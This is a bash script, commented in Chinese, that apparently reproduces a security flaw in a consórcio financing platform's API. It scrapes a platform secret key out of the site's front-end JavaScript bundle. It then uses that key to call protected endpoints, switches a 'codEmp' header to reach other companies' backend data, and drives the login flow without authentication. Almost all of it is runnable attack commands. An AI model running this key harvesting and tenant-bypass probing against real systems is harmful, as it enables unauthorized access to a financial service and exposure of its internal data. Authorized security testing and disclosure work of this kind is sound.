#!/usr/bin/env bash
# siensapi 平台级密钥 autorizado 探测 / 复现（含 codEmp 企业号越权测试）
# KEY 与 API_HOST 均从目标前端 bundle 现场提取，不硬编码。
set -u
FE_HOST="${1:?前端主机，如 netatend.example.com}"
API_BASE="${2:?API 基址，如 https://api.example.com:8443}"

TMP=$(mktemp -d); cd "$TMP" || exit 1

# 1) 取首页 HTML，定位主包
curl -sk --noproxy '*' "https://${FE_HOST}/" -o index.html
HASH=$(grep -oE 'main\.[0-9a-f]{6,}\.js' index.html | head -1)
echo "[*] bundle: ${HASH}"
curl -sk --noproxy '*' "https://${FE_HOST}/static/js/${HASH}" -o main.js
ls -l main.js

# 2) 抠密钥与 API 基址
KEY=$(grep -oE 'api-ferraz-[A-Za-z0-9!\[\]]{10,}' main.js | head -1)
echo "[*] KEY = ${KEY:-<not found>}"
grep -oE 'REACT_APP_[A-Z_]+:"[^"]*"' main.js | sort -u | head -20

[ -z "${KEY:-}" ] && { echo "[-] 未在 bundle 中找到平台密钥，停止"; exit 1; }
A="${API_BASE%/}"

echo
echo "===== 1) 正控：/cep 带 autorizado ====="
curl -sk --noproxy '*' -i "${A}/cep?cep=01001000" -H "autorizado: ${KEY}"

echo
echo "===== 2) 负控：/cep 不带头（应 404 Autorizado sem validaçāo）====="
curl -sk --noproxy '*' -i "${A}/cep?cep=01001000"

echo
echo "===== 3) /bancos ====="
curl -sk --noproxy '*' -i "${A}/bancos" -H "autorizado: ${KEY}"

echo
echo "===== 4) /consorciado/consolidada（假 CPF，期望 403 但回显 Prog/Usu/Emp → 已进后台）====="
curl -sk --noproxy '*' -i "${A}/consorciado/consolidada?gruposCotas=1&cpfCnpj=00000000000" \
  -H "autorizado: ${KEY}" -H "segmento: BAS"

echo
echo "===== 5) codEmp 头越权：切换后端企业号，观察报错里的 CodEmp / NmPrg / 000Dir ====="
for E in 01 02 03 04 10; do
  echo "--- codEmp: ${E} ---"
  curl -sk --noproxy '*' -i "${A}/consorciado/consolidada?cpfCnpj=00000000000" \
    -H "autorizado: ${KEY}" -H "segmento: BAS" -H "codEmp: ${E}"
  echo
done
# 判据：codEmp 变化 → 报错里的 CodEmp(x) 随之变化，且 NmPrg/000Dir 不同 = 后端企业号被透传。
# codEmp=01/02/03 常见"正常查询（CPF 不存在）"，04+ 或高位值常见 TpErro(ABERTURA ) 报企业文件不存在。

echo
echo "===== 6) 未鉴权驱动登录流程（换内部程序，仍只回显实现细节）====="
curl -sk --noproxy '*' -i -X POST "${A}/consorciado/login" \
  -H "autorizado: ${KEY}" -H "segmento: BAS" -H "codEmp: 10" \
  -H "Content-Type: application/json" \
  -d '{"grupo":"001","quota":"000001","senha":"x","digito":"1","cpfCnpj":"00000000000"}'

echo
echo "===== 7) 对照：/consorciado/extrato（仍需客户 token，期望 401）====="
curl -sk --noproxy '*' -i "${A}/consorciado/extrato" -H "autorizado: ${KEY}"